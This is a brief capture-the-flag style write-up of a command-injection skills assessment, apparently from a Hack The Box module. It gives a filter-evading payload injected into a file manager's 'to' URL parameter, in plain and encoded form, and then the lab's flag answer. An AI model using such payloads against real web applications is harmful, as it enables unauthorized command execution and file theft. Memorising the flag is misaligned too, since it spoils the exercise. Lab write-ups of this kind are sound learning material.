Skills Assessment

You are contracted to perform a penetration test for a company, and through your pentest, you stumble upon an interesting file manager web application. As file managers tend to execute system commands, you are interested in testing for command injection vulnerabilities.

Use the various techniques presented in this module to detect a command injection vulnerability and then exploit it, evading any filters in place.

Question 1
What is the content of '/flag.txt'?

on the browser i notice a request that moves file or copy file. So i added my payload 
http://154.57.164.71:36480/index.php?to=tmp&'c'at${PATH:0:1}flag.txt&from=51459716.txt&finish=1&move=1

in url encode 
on the browser : http://154.57.164.71:36480/index.php?to=tmp%26%27c%27at%09${PATH:0:1}flag.txt&from=51459716.txt&finish=1&move=1

Answer : HTB{c0mm4nd3r_1nj3c70r}